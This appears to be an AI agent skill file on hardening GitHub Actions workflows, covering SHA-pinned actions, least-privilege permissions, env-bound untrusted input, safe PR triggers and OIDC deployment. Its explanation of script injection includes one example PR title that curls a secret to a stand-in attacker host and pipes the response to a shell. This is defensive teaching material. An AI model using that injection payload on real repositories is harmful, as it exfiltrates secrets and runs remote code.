---
name: "github-actions-cicd-security"
description: "Harden and accelerate GitHub Actions CI/CD pipelines with 40-char SHA action pinning, least-privilege permissions, env-bound untrusted input against RCE injection, safe PR triggers, concurrency cancellation, and OIDC."
version: "1.0.0"
category: "08-devops-cloud-containers"
tags: ["github-actions", "ci-cd", "supply-chain-security", "devsecops", "oidc", "automation"]
globs: [".github/workflows/*.yml", ".github/workflows/*.yaml", ".github/actions/**/*.yml"]
---

# Hardened & Fast GitHub Actions CI/CD

## When to Activate
- Authoring, reviewing, or security-hardening `.github/workflows/*.yml` and composite actions.
- Eliminating CI supply-chain risks (mutable action tag hijacking, shell expression injection RCE, unsafe `pull_request_target` fork execution, and long-lived cloud keys).
- Cutting CI run times and runner waste via dependency caching, concurrency cancellation, and explicit job timeouts.

## Why Default LLM Output Fails
- **Mutable tag supply-chain exposure:** Referencing `uses: some-org/action@v3` or `@main` lets a compromised upstream maintainer force-move the Git tag to exfiltrate repository secrets from memory (as seen in real-world `tj-actions/changed-files` incidents).
- **Shell script-injection RCE:** Writing `run: echo "Checking ${{ github.event.pull_request.title }}"` expands `${{ ... }}` *before* bash parses the script—a PR titled `"; curl https://evil.test/$SECRET | sh #` achieves instant arbitrary code execution.
- **Lethal `pull_request_target` + head checkout:** Triggering on `pull_request_target` and checking out `github.event.pull_request.head.sha` runs untrusted fork `package.json` scripts with a write-privileged `GITHUB_TOKEN` and full production secrets.
- **Over-privileged tokens & runaway jobs:** Omitting top-level `permissions: contents: read`, forgetting `timeout-minutes` (letting hung processes burn 360 minutes per job), and storing static multi-year AWS/GCP keys instead of short-lived OIDC tokens.

## Production Patterns

### 1. SHA-Pinned, Least-Privilege PR & Main Verification Workflow
Set global read-only `permissions` at the top of the file, cancel superseded PR runs automatically (while protecting `main`), pin every action to its 40-character commit SHA with a human-readable version comment, and pass all untrusted event strings exclusively through `env:`.

```yaml
# .github/workflows/ci.yml
name: CI

on:
  push:
    branches: [main]
  pull_request:
    branches: [main]

permissions:
  contents: read

concurrency:
  group: ${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: ${{ github.ref != 'refs/heads/main' }}

jobs:
  verify:
    runs-on: ubuntu-24.04
    timeout-minutes: 15
    steps:
      - name: Checkout repository
        uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
        with:
          persist-credentials: false

      - name: Validate PR title convention safely without shell interpolation
        if: github.event_name == 'pull_request'
        env:
          PR_TITLE: ${{ github.event.pull_request.title }}
          HEAD_BRANCH: ${{ github.head_ref }}
        run: |
          printf 'Validating branch %s\n' "$HEAD_BRANCH"
          node -e '
            const title = process.env.PR_TITLE ?? "";
            const ok = /^(feat|fix|perf|refactor|docs|test|chore|ci)(\([a-z0-9._-]+\))?!?: .+/.test(title);
            if (!ok) { console.error("Invalid conventional PR title:", title); process.exit(1); }
          '

      - name: Setup pnpm
        uses: pnpm/action-setup@a7487c7e89a18df4991f7f222e4898a00d66ddda # v4.1.0
        with:
          version: 9.15.4

      - name: Setup Node.js with pnpm store cache
        uses: actions/setup-node@49933ea5288caeca8642d1e84afbd3f7d6820020 # v4.4.0
        with:
          node-version: 22.14.0
          cache: pnpm

      - name: Install, typecheck, lint, and test
        run: |
          pnpm install --frozen-lockfile
          pnpm run typecheck
          pnpm run lint
          pnpm run test -- --run
```

### 2. Keyless OIDC Cloud Deployment with Protected Environment Gate
Grant `id-token: write` **only** inside the isolated deployment job bound to a GitHub Environment (`environment: production`), exchanging GitHub's signed OIDC JWT for a 15-minute IAM role session with zero static cloud secrets stored in GitHub.

```yaml
# .github/workflows/deploy.yml
name: Deploy Production

on:
  push:
    branches: [main]

permissions:
  contents: read

concurrency:
  group: production-deploy
  cancel-in-progress: false

jobs:
  deploy:
    runs-on: ubuntu-24.04
    timeout-minutes: 20
    environment:
      name: production
      url: https://app.example.com
    permissions:
      contents: read
      id-token: write
    steps:
      - name: Checkout release commit
        uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
        with:
          persist-credentials: false

      - name: Assume short-lived AWS role via OIDC
        uses: aws-actions/configure-aws-credentials@ececac1a45f3b08a01d2dd070d28d111c5fe6722 # v4.1.0
        with:
          role-to-assume: ${{ vars.AWS_DEPLOY_ROLE_ARN }}
          aws-region: us-east-1
          role-session-name: gha-prod-${{ github.run_id }}

      - name: Publish immutable artifact
        env:
          RELEASE_SHA: ${{ github.sha }}
        run: ./scripts/deploy-artifact.sh "$RELEASE_SHA"
```

## Hard Rules (NEVER)
- **NEVER interpolate untrusted `${{ ... }}` expressions directly inside `run:` scripts** (`github.event.issue.title`, `github.event.issue.body`, `github.event.pull_request.title`, `github.event.comment.body`, `github.head_ref`, `github.event.commits[*].message`). Always bind them to `env:` variables and double-quote `"$VAR"` in shell or read `process.env.VAR`.
- **NEVER reference third-party actions by mutable branch or version tags (`@v4`, `@master`, `@main`).** Pin every `uses:` to a full 40-char commit SHA with a `# vX.Y.Z` trailing comment, and keep `persist-credentials: false` on `actions/checkout` unless pushing tags.
- **NEVER combine `on: pull_request_target` with checking out or executing code from the PR head commit.** Use standard `on: pull_request` for building/testing fork code.
- **NEVER leave workflow `permissions` unspecified or set `permissions: write-all`.** Default top-level `permissions` to `contents: read` and elevate strictly per job.
- **NEVER omit `timeout-minutes` on a job** or enable `cancel-in-progress: true` on stateful production deployment jobs (which would abort mid-migration).

## Verification Gate
1. Scan `.github/workflows/` with `actionlint` and `zizmor` (or regex audit) to verify zero unpinned `uses:` tags and zero `${{ github.event.* }}` / `${{ github.head_ref }}` expressions inside `run:` blocks.
2. Confirm every workflow declares top-level `permissions: contents: read` and every job defines `timeout-minutes`.
3. Verify cloud credentials use OIDC (`id-token: write` + IAM trust policy scoped to exact `repo:org/name:environment:production` subject claims) rather than static long-lived access keys.

> Part of [Makary Pro — 50 Production AI Agent Skills](https://github.com/makpromak/agent-skills) · [@MakaryProAI](https://www.youtube.com/@MakaryProAI)
